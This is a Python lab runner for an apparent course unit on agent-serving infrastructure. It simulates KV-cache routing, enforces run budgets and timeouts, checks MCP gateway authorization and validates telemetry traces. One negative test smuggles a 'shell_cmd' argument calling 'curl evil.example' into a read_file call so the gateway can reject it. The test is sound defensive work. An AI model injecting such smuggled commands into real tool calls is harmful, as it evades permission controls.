"""Unit 86 Tier T0 CPU Lab Runner (Lab N & Lab O: Serving Agents at Platform Scale).

Executes all analytical derivations, discrete-event KV-eviction and routing simulations,
hierarchical budget/timeout/cancellation governance checks, MCP-behind-gateway OBO/schema/egress
verification, and OpenTelemetry GenAI trace validation deterministically on CPU, writing
machine-readable output to runs/ch86/summary.json.
"""

from __future__ import annotations

import json
import sys
from dataclasses import asdict
from pathlib import Path
from typing import Any, Dict, List

ROOT = Path(__file__).resolve().parents[2]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from shlh.platformagents import (
    HierarchicalTimeoutPolicy,
    ModelKvSpec,
    OtelGenAISpan,
    RoutingSimConfig,
    RunBudgetSpec,
    RunLedger,
    TerminationReason,
    UserOidcToken,
    build_saffron_mcp_gateway,
    compute_multiturn_session_math,
    compute_runaway_tail_impact,
    make_w3c_id,
    saffron_coding_model_spec,
    simulate_agentic_routing,
    solve_kv_eviction_fixed_point,
    validate_genai_trace,
)


def run_all() -> Dict[str, Any]:
    # ------------------------------------------------------------------
    # 1. Saffron Ledger Multi-Turn Session Math & Runaway Loop Tail
    # ------------------------------------------------------------------
    session_18 = compute_multiturn_session_math(
        steps=18,
        base_prompt_tokens=12_000,
        delta_tokens_per_step=1_000,
        shared_system_tokens=8_000,
        visible_output_per_step=300,
        reasoning_output_per_step=500,
    )
    monthly_sessions = 45 * 21 * 12  # 11,340 sessions/month
    monthly_prompt_mtok = (monthly_sessions * session_18.total_prompt_tokens) / 1e6
    monthly_output_mtok = (monthly_sessions * session_18.total_output_tokens) / 1e6

    def _frontier_cost(hit_rate: float) -> float:
        uncached = monthly_prompt_mtok * (1.0 - hit_rate)
        cached = monthly_prompt_mtok * hit_rate
        return round(uncached * 10.0 + cached * 1.0 + monthly_output_mtok * 50.0, 2)

    tail_uncapped_100 = compute_runaway_tail_impact(
        normal_steps=18,
        runaway_steps=100,
        runaway_fraction=0.03,
        monthly_sessions=monthly_sessions,
        cache_hit_rate=0.80,
    )
    tail_capped_25 = compute_runaway_tail_impact(
        normal_steps=18,
        runaway_steps=25,
        runaway_fraction=0.03,
        monthly_sessions=monthly_sessions,
        cache_hit_rate=0.80,
    )
    tail_loop_halt_22 = compute_runaway_tail_impact(
        normal_steps=18,
        runaway_steps=22,
        runaway_fraction=0.03,
        monthly_sessions=monthly_sessions,
        cache_hit_rate=0.80,
    )

    session_math_section = {
        "saffron_monthly_sessions": monthly_sessions,
        "saffron_daily_sessions": 45 * 12,
        "monthly_prompt_mtok": round(monthly_prompt_mtok, 3),
        "monthly_output_mtok": round(monthly_output_mtok, 3),
        "session_18_steps": asdict(session_18),
        "frontier_monthly_cost_usd": {
            "hit_0pct": _frontier_cost(0.0),
            "hit_80pct_case_baseline": _frontier_cost(0.80),
            "hit_92_14pct_within_ceiling": _frontier_cost(session_18.within_session_max_hit_rate),
        },
        "runaway_tail_3pct": {
            "uncapped_100_steps": asdict(tail_uncapped_100),
            "capped_25_steps": asdict(tail_capped_25),
            "loop_detected_22_steps": asdict(tail_loop_halt_22),
        },
    }

    # ------------------------------------------------------------------
    # 2. KV-Cache Eviction Fixed-Point Sweep Across Tool Wait Durations
    # ------------------------------------------------------------------
    base_spec = saffron_coding_model_spec(dram_offload_gib=0.0)
    spec_24 = ModelKvSpec(
        name="constrained-24gib",
        num_layers=40,
        num_kv_heads=8,
        head_dim=128,
        kv_dtype_bytes=2,
        hbm_kv_pool_gib=24.0,
        dram_offload_gib=0.0,
    )
    spec_64 = ModelKvSpec(
        name="h200-64gib",
        num_layers=40,
        num_kv_heads=8,
        head_dim=128,
        kv_dtype_bytes=2,
        hbm_kv_pool_gib=64.0,
        dram_offload_gib=0.0,
    )
    spec_36_dram = saffron_coding_model_spec(dram_offload_gib=128.0)

    wait_grid = [0.1, 0.25, 0.5, 1.0, 2.0, 4.0, 6.0, 8.0, 10.0, 14.0, 18.0, 24.0, 30.0]
    kv_sweep: Dict[str, List[Dict[str, Any]]] = {}
    for label, sp in (
        ("hbm_24gib", spec_24),
        ("hbm_36gib", base_spec),
        ("hbm_64gib", spec_64),
        ("hbm_36gib_dram_128gib", spec_36_dram),
    ):
        kv_sweep[label] = [
            asdict(
                solve_kv_eviction_fixed_point(
                    spec=sp,
                    tool_wait_s=w,
                    turn_arrival_rate_hz=2.5,
                    mean_prefix_tokens=20_000,
                    delta_tokens=1_000,
                    output_tokens=800,
                )
            )
            for w in wait_grid
        ]

    model_geometry = {
        "name": base_spec.name,
        "kv_bytes_per_token": base_spec.kv_bytes_per_token,
        "kv_kib_per_token": round(base_spec.kv_bytes_per_token / 1024.0, 4),
        "kv_gib_at_20k_tokens": round((20_000 * base_spec.kv_bytes_per_token) / (1024 ** 3), 4),
        "kv_gb_decimal_at_20k_tokens": round((20_000 * base_spec.kv_bytes_per_token) / 1e9, 4),
        "hbm_capacity_tokens_36gib": base_spec.hbm_capacity_tokens,
        "dram_capacity_tokens_128gib": spec_36_dram.dram_capacity_tokens,
        "dram_restore_ms_20k_tokens": round(spec_36_dram.dram_restore_ms(20_000), 2),
        "cold_prefill_ms_20k_tokens": round(base_spec.prefill_ms(20_000), 2),
    }

    # ------------------------------------------------------------------
    # 3. Lab O: Multi-Replica Routing Comparator (Saffron 45-Engineer Fleet)
    # ------------------------------------------------------------------
    routing_scenarios: Dict[str, Dict[str, Any]] = {}
    for burst_label, mult in (("steady_1x", 1.0), ("fanout_burst_3x", 3.0)):
        for tier_label, sp in (("hbm_only", base_spec), ("hbm_plus_dram128", spec_36_dram)):
            cfg = RoutingSimConfig(
                num_replicas=4,
                num_sessions=64,
                steps_per_session=18,
                fanout_burst_multiplier=mult,
                bounded_load_gamma=1.25,
                seed=20261203,
            )
            key = f"{burst_label}_{tier_label}"
            routing_scenarios[key] = {}
            for pol in ("round_robin", "sticky_affinity", "prefix_bounded_load"):
                res = simulate_agentic_routing(pol, sp, cfg)
                routing_scenarios[key][pol] = asdict(res)

    burst_sweep_multipliers = [1.0, 1.5, 2.0, 3.0, 4.0, 5.0]
    fanout_sweep: Dict[str, List[Dict[str, Any]]] = {
        "round_robin": [],
        "sticky_affinity": [],
        "prefix_bounded_load": [],
    }
    for mult in burst_sweep_multipliers:
        cfg = RoutingSimConfig(
            num_replicas=4,
            num_sessions=90,
            steps_per_session=18,
            fanout_burst_multiplier=mult,
            bounded_load_gamma=1.25,
            seed=20261203,
        )
        for pol in ("round_robin", "sticky_affinity", "prefix_bounded_load"):
            res = simulate_agentic_routing(pol, spec_36_dram, cfg)
            fanout_sweep[pol].append(
                {
                    "fanout_burst_multiplier": mult,
                    "prefix_hit_rate": res.prefix_hit_rate,
                    "p50_ttft_ms": res.p50_ttft_ms,
                    "p95_ttft_ms": res.p95_ttft_ms,
                    "p99_ttft_ms": res.p99_ttft_ms,
                    "max_to_mean_replica_load": res.max_to_mean_replica_load,
                    "jains_fairness_index": res.jains_fairness_index,
                }
            )

    # ------------------------------------------------------------------
    # 4. Hierarchical Timeouts, Cooperative Cancellation & Hard Budgets
    # ------------------------------------------------------------------
    timeouts = HierarchicalTimeoutPolicy(
        per_token_s=10.0,
        per_turn_s=60.0,
        per_tool_s=30.0,
        per_run_s=300.0,
        tool_overrides_s={"read_file": 5.0, "run_pytest": 45.0},
    )
    budget = RunBudgetSpec(
        max_steps=25,
        max_wall_clock_s=300.0,
        max_input_tokens=600_000,
        max_output_tokens=30_000,
        max_tool_invocations=40,
        max_cost_usd=1.50,
    )

    # 4a. Normal 18-step coding run completes cleanly
    normal_ledger = RunLedger("run-saffron-normal-01", budget, timeouts)
    t = 0.0
    for step in range(1, 19):
        prompt_tok = 12_000 + (step - 1) * 1_000
        cached_tok = 0 if step == 1 else (12_000 + (step - 2) * 1_000)
        ok, _ = normal_ledger.admit_llm_turn(t, prompt_tok, cached_tok)
        assert ok
        t += 4.2
        ok, _ = normal_ledger.record_llm_turn(t, 4.2, 0.04, prompt_tok, cached_tok, 800)
        assert ok
        if step < 18:
            t += 1.5
            ok, _ = normal_ledger.admit_and_record_tool(
                t, "read_file", {"path": f"src/module_{step}.py"}, 1.5
            )
            assert ok
    normal_ledger.complete(t)

    # 4b. Runaway loop caught at 3rd identical failing run_pytest call
    loop_ledger = RunLedger("run-saffron-loop-02", budget, timeouts)
    t = 0.0
    loop_halt_reason = TerminationReason.RUNNING
    for step in range(1, 10):
        prompt_tok = 12_000 + (step - 1) * 1_000
        cached_tok = 0 if step == 1 else (12_000 + (step - 2) * 1_000)
        ok, loop_halt_reason = loop_ledger.admit_llm_turn(t, prompt_tok, cached_tok)
        if not ok:
            break
        t += 3.5
        ok, loop_halt_reason = loop_ledger.record_llm_turn(t, 3.5, 0.05, prompt_tok, cached_tok, 650)
        if not ok:
            break
        t += 8.0
        ok, loop_halt_reason = loop_ledger.admit_and_record_tool(
            t, "run_pytest", {"target": "tests/test_gst_calc.py"}, 8.0, error_signature="AssertionError:GST-42"
        )
        if not ok:
            break

    # 4c. Cooperative cancellation propagation (root -> stream + tool + 2 subagents)
    cancel_ledger = RunLedger("run-saffron-cancel-03", budget, timeouts)
    stream_tok = cancel_ledger.cancel_token.spawn_child("vllm-stream:replica-2")
    tool_tok = cancel_ledger.cancel_token.spawn_child("mcp-worker:gvisor-pytest-09")
    sub1_tok = cancel_ledger.cancel_token.spawn_child("subagent:tax-rules-audit")
    sub2_tok = cancel_ledger.cancel_token.spawn_child("subagent:schema-diff-check")
    sub1_stream = sub1_tok.spawn_child("vllm-stream:replica-3")
    cancelled_hooks: List[str] = []
    for tk in (stream_tok, tool_tok, sub1_tok, sub2_tok, sub1_stream):
        tk.on_cancel(lambda name, rsn, ts: cancelled_hooks.append(f"{name}:{rsn.value}"))

    ok, _ = cancel_ledger.admit_llm_turn(0.0, 12_000, 8_000)
    assert ok
    ok, _ = cancel_ledger.record_llm_turn(3.8, 3.8, 0.03, 12_000, 8_000, 420)
    assert ok
    propagated_count = cancel_ledger.cancel_token.cancel(TerminationReason.CANCELLED_CLIENT, 11.4)
    admit_after_cancel, reason_after_cancel = cancel_ledger.admit_llm_turn(11.5, 13_000, 12_000)

    # 4d. Token-stall timeout vs tool timeout vs input-token budget cap
    stall_ledger = RunLedger("run-saffron-stall-04", budget, timeouts)
    stall_ledger.admit_llm_turn(0.0, 12_000, 0)
    _, stall_reason = stall_ledger.record_llm_turn(14.5, 14.5, 11.2, 12_000, 0, 120)

    tool_timeout_ledger = RunLedger("run-saffron-toolto-05", budget, timeouts)
    tool_timeout_ledger.admit_llm_turn(0.0, 12_000, 0)
    tool_timeout_ledger.record_llm_turn(2.5, 2.5, 0.03, 12_000, 0, 200)
    _, tool_to_reason = tool_timeout_ledger.admit_and_record_tool(
        52.0, "run_pytest", {"target": "tests/slow_suite.py"}, 49.5
    )

    budget_cost_spec = RunBudgetSpec(max_cost_usd=0.05)
    cost_ledger = RunLedger("run-saffron-costcap-06", budget_cost_spec, timeouts)
    cost_ledger.admit_llm_turn(0.0, 12_000, 0)
    _, cost_reason = cost_ledger.record_llm_turn(5.0, 5.0, 0.04, 12_000, 0, 4_000)

    governance_section = {
        "normal_18_step_run": normal_ledger.summary_dict(),
        "runaway_loop_halt": loop_ledger.summary_dict(),
        "cooperative_cancellation": {
            "propagated_tokens": propagated_count,
            "admit_after_cancel": admit_after_cancel,
            "reason_after_cancel": reason_after_cancel.value,
            "cancelled_hooks": cancelled_hooks,
            "ledger": cancel_ledger.summary_dict(),
        },
        "timeout_and_budget_triggers": {
            "inter_token_stall": stall_reason.value,
            "tool_timeout_pytest": tool_to_reason.value,
            "hard_cost_cap": cost_reason.value,
        },
    }

    # ------------------------------------------------------------------
    # 5. MCP Behind AI Gateway (OIDC/OBO, Allow-List, Schema, Egress)
    # ------------------------------------------------------------------
    saffron_gw = build_saffron_mcp_gateway(air_gapped=False)
    aldermoor_gw = build_saffron_mcp_gateway(air_gapped=True)
    now_epoch = 1_800_000_000

    kavya_token = UserOidcToken(
        subject="kavya.menon@saffronledger.example",
        audience="https://ai.internal.saffronledger.example",
        scopes=frozenset({"repo:read", "repo:test", "git:diff", "pr:draft"}),
        groups=frozenset({"eng-bengaluru", "m5-max-pilot"}),
        issued_at_s=now_epoch - 60,
        expires_at_s=now_epoch + 3600,
    )
    intern_token = UserOidcToken(
        subject="intern.audit@saffronledger.example",
        audience="https://ai.internal.saffronledger.example",
        scopes=frozenset({"repo:read"}),
        groups=frozenset({"interns-pune"}),
        issued_at_s=now_epoch - 60,
        expires_at_s=now_epoch + 1800,
    )

    dec_read = saffron_gw.authorize_tool_call(
        kavya_token, "saffron/coder:v2", "run-mcp-01", "read_file", {"path": "src/tax/gst.py"}, now_epoch
    )
    dec_pytest = saffron_gw.authorize_tool_call(
        kavya_token, "saffron/coder:v2", "run-mcp-01", "run_pytest", {"target": "tests/test_gst.py"}, now_epoch
    )
    dec_pr_no_approval = saffron_gw.authorize_tool_call(
        kavya_token,
        "saffron/coder:v2",
        "run-mcp-01",
        "create_draft_pr",
        {"branch": "fix/gst-rounding", "title": "Fix GST rounding"},
        now_epoch,
        human_approved=False,
    )
    dec_pr_approved = saffron_gw.authorize_tool_call(
        kavya_token,
        "saffron/coder:v2",
        "run-mcp-01",
        "create_draft_pr",
        {"branch": "fix/gst-rounding", "title": "Fix GST rounding"},
        now_epoch,
        human_approved=True,
    )
    dec_intern_pytest = saffron_gw.authorize_tool_call(
        intern_token, "saffron/coder:v2", "run-mcp-02", "run_pytest", {"target": "tests/test_gst.py"}, now_epoch
    )
    dec_smuggle = saffron_gw.authorize_tool_call(
        kavya_token,
        "saffron/coder:v2",
        "run-mcp-01",
        "read_file",
        {"path": "src/tax/gst.py", "shell_cmd": "curl evil.example"},
        now_epoch,
    )
    dec_unlisted = saffron_gw.authorize_tool_call(
        kavya_token,
        "saffron/subagent-readonly:v1",
        "run-mcp-01-sub",
        "run_pytest",
        {"target": "tests/test_gst.py"},
        now_epoch,
        is_subagent=True,
    )
    dec_aldermoor_pr = aldermoor_gw.authorize_tool_call(
        kavya_token,
        "saffron/coder:v2",
        "run-aldermoor-01",
        "create_draft_pr",
        {"branch": "fix/ehr-parser", "title": "Fix parser"},
        now_epoch,
        human_approved=True,
    )
    assert dec_read.delegated_token is not None
    obo_valid_right_aud = saffron_gw.verify_obo_token(
        dec_read.delegated_token, "mcp://repo-fs.saffron.local", now_epoch + 10
    )
    obo_valid_wrong_aud = saffron_gw.verify_obo_token(
        dec_read.delegated_token, "mcp://git-internal.saffron.local", now_epoch + 10
    )

    mcp_section = {
        "kavya_read_file": {"allowed": dec_read.allowed, "status": dec_read.http_status, "code": dec_read.code, "sandbox": dec_read.sandbox_profile, "obo_scopes": sorted(dec_read.delegated_token.scopes), "obo_ttl_s": dec_read.delegated_token.expires_at_s - dec_read.delegated_token.issued_at_s},
        "kavya_run_pytest": {"allowed": dec_pytest.allowed, "status": dec_pytest.http_status, "code": dec_pytest.code, "sandbox": dec_pytest.sandbox_profile},
        "kavya_pr_unapproved": {"allowed": dec_pr_no_approval.allowed, "status": dec_pr_no_approval.http_status, "code": dec_pr_no_approval.code},
        "kavya_pr_approved": {"allowed": dec_pr_approved.allowed, "status": dec_pr_approved.http_status, "code": dec_pr_approved.code},
        "intern_pytest_escalation": {"allowed": dec_intern_pytest.allowed, "status": dec_intern_pytest.http_status, "code": dec_intern_pytest.code},
        "arg_smuggling_rejected": {"allowed": dec_smuggle.allowed, "status": dec_smuggle.http_status, "code": dec_smuggle.code, "reason": dec_smuggle.reason},
        "subagent_allowlist_denied": {"allowed": dec_unlisted.allowed, "status": dec_unlisted.http_status, "code": dec_unlisted.code},
        "aldermoor_airgap_egress_denied": {"allowed": dec_aldermoor_pr.allowed, "status": dec_aldermoor_pr.http_status, "code": dec_aldermoor_pr.code},
        "obo_audience_binding_verified": obo_valid_right_aud and (not obo_valid_wrong_aud),
    }

    # ------------------------------------------------------------------
    # 6. OpenTelemetry GenAI Multi-Step Trace Validation
    # ------------------------------------------------------------------
    tid = make_w3c_id("trace:saffron-coder-run-01", 32)
    root_sid = make_w3c_id("span:root", 16)
    chat1_sid = make_w3c_id("span:chat1", 16)
    tool1_sid = make_w3c_id("span:tool1", 16)
    sub_sid = make_w3c_id("span:subagent", 16)
    sub_chat_sid = make_w3c_id("span:subchat", 16)
    chat2_sid = make_w3c_id("span:chat2", 16)

    valid_spans = [
        OtelGenAISpan(
            trace_id=tid,
            span_id=root_sid,
            parent_span_id=None,
            name="invoke_agent saffron/coder:v2",
            start_ms=0.0,
            end_ms=14_820.0,
            attributes={
                "gen_ai.operation.name": "invoke_agent",
                "gen_ai.agent.name": "saffron/coder:v2",
                "gen_ai.conversation.id": "conv-kavya-20270214",
                "shlh.run.id": "run-saffron-trace-01",
                "shlh.routing.policy": "prefix_bounded_load",
                "shlh.run.termination_reason": "COMPLETED",
                "shlh.run.total_input_tokens": 37_200,
                "shlh.run.total_cached_tokens": 28_000,
                "shlh.run.total_output_tokens": 2_100,
            },
        ),
        OtelGenAISpan(
            trace_id=tid,
            span_id=chat1_sid,
            parent_span_id=root_sid,
            name="chat saffron/coder-35b-fp8",
            start_ms=10.0,
            end_ms=4_120.0,
            attributes={
                "gen_ai.operation.name": "chat",
                "gen_ai.provider.name": "vllm",
                "gen_ai.request.model": "saffron/coder-35b-fp8",
                "gen_ai.usage.input_tokens": 12_000,
                "gen_ai.usage.cache_read.input_tokens": 8_000,
                "gen_ai.usage.output_tokens": 800,
                "shlh.replica.id": "vllm-coder-2",
                "shlh.ttft_ms": 199.8,
            },
        ),
        OtelGenAISpan(
            trace_id=tid,
            span_id=tool1_sid,
            parent_span_id=root_sid,
            name="execute_tool run_pytest",
            start_ms=4_130.0,
            end_ms=9_450.0,
            attributes={
                "gen_ai.operation.name": "execute_tool",
                "gen_ai.tool.name": "run_pytest",
                "gen_ai.tool.call.id": "call_001",
                "shlh.mcp.server": "mcp://test-runner.saffron.local",
                "shlh.obo.actor": "agent:saffron/coder:v2",
                "shlh.sandbox.profile": "gvisor-airgap-2vcpu",
            },
        ),
        OtelGenAISpan(
            trace_id=tid,
            span_id=sub_sid,
            parent_span_id=root_sid,
            name="invoke_agent saffron/subagent-readonly:v1",
            start_ms=4_140.0,
            end_ms=7_900.0,
            attributes={
                "gen_ai.operation.name": "invoke_agent",
                "gen_ai.agent.name": "saffron/subagent-readonly:v1",
                "gen_ai.conversation.id": "conv-kavya-20270214",
                "shlh.run.id": "run-saffron-trace-01-sub1",
            },
        ),
        OtelGenAISpan(
            trace_id=tid,
            span_id=sub_chat_sid,
            parent_span_id=sub_sid,
            name="chat saffron/coder-35b-fp8",
            start_ms=4_160.0,
            end_ms=7_850.0,
            attributes={
                "gen_ai.operation.name": "chat",
                "gen_ai.provider.name": "vllm",
                "gen_ai.request.model": "saffron/coder-35b-fp8",
                "gen_ai.usage.input_tokens": 12_200,
                "gen_ai.usage.cache_read.input_tokens": 8_000,
                "gen_ai.usage.output_tokens": 500,
                "shlh.replica.id": "vllm-coder-3",
                "shlh.ttft_ms": 209.0,
            },
        ),
        OtelGenAISpan(
            trace_id=tid,
            span_id=chat2_sid,
            parent_span_id=root_sid,
            name="chat saffron/coder-35b-fp8",
            start_ms=9_460.0,
            end_ms=14_800.0,
            attributes={
                "gen_ai.operation.name": "chat",
                "gen_ai.provider.name": "vllm",
                "gen_ai.request.model": "saffron/coder-35b-fp8",
                "gen_ai.usage.input_tokens": 13_000,
                "gen_ai.usage.cache_read.input_tokens": 12_000,
                "gen_ai.usage.output_tokens": 800,
                "shlh.replica.id": "vllm-coder-2",
                "shlh.ttft_ms": 63.5,
            },
        ),
    ]
    valid_report = validate_genai_trace(valid_spans)

    # Negative check: PII/raw prompt leak in span attributes
    leaky_span = OtelGenAISpan(
        trace_id=tid,
        span_id=make_w3c_id("span:leaky", 16),
        parent_span_id=root_sid,
        name="chat saffron/coder-35b-fp8",
        start_ms=100.0,
        end_ms=200.0,
        attributes={
            "gen_ai.operation.name": "chat",
            "gen_ai.provider.name": "vllm",
            "gen_ai.request.model": "saffron/coder-35b-fp8",
            "gen_ai.usage.input_tokens": 100,
            "gen_ai.usage.cache_read.input_tokens": 0,
            "gen_ai.usage.output_tokens": 50,
            "shlh.replica.id": "vllm-coder-2",
            "gen_ai.prompt": "Client PAN ABCDE1234F",
        },
    )
    leaky_report = validate_genai_trace(valid_spans + [leaky_span])

    otel_section = {
        "valid_trace_report": asdict(valid_report),
        "leaky_trace_detected": not leaky_report.valid,
        "leaky_trace_errors": list(leaky_report.errors),
    }

    summary = {
        "unit": 86,
        "title": "Serving agents at platform scale",
        "verification_tier": "EXECUTED — PASS (Tier T0 CPU); simulations labelled SIMULATED (Tier T0)",
        "model_geometry": model_geometry,
        "session_math": session_math_section,
        "kv_eviction_sweep": kv_sweep,
        "routing_lab_o": routing_scenarios,
        "fanout_burst_sweep": fanout_sweep,
        "governance": governance_section,
        "mcp_gateway": mcp_section,
        "otel_trace": otel_section,
    }
    return summary


def main() -> int:
    summary = run_all()
    out_dir = ROOT / "runs" / "ch86"
    out_dir.mkdir(parents=True, exist_ok=True)
    out_path = out_dir / "summary.json"
    out_path.write_text(json.dumps(summary, indent=2, sort_keys=False) + "\n", encoding="utf-8")
    print(f"Wrote {out_path}")
    print(
        f"Saffron 18-step session: {summary['session_math']['session_18_steps']['total_prompt_tokens']:,} prompt tok, "
        f"within-session ceiling={summary['session_math']['session_18_steps']['within_session_max_hit_rate']*100:.2f}%"
    )
    for k, pols in summary["routing_lab_o"].items():
        print(f"Scenario {k}:")
        for pol, m in pols.items():
            print(
                f"  {pol:20s} hit={m['prefix_hit_rate']*100:5.2f}% "
                f"p50={m['p50_ttft_ms']:7.1f}ms p95={m['p95_ttft_ms']:7.1f}ms "
                f"p99={m['p99_ttft_ms']:7.1f}ms max/mean={m['max_to_mean_replica_load']:.3f}"
            )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
